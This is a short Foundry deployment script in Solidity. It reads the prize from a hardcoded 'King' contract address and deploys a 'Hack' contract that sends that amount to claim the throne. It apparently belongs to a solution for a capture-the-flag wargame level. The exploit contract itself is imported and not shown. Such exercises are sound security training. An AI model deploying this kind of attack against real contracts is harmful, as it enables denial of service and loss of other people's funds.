//SPDX-License-Identifier:MIT

import {Script, console} from "forge-std/Script.sol";
import {Hack, IKing} from "../src/KingHack.sol";

contract DeployKingHack is Script {
    function run() public {
        address payable target = payable(
            0xE58F067e31CCC262147FD88480dAb22b78b77115
        );
        uint256 amount = IKing(target).prize();
        vm.startBroadcast();
        Hack newHack = new Hack{value: amount}(target);
        vm.stopBroadcast();
        address newKing = newHack.newKing();
        console.log("newKing address ", newKing);
        console.log("newHack address ", address(newHack));
    }
}
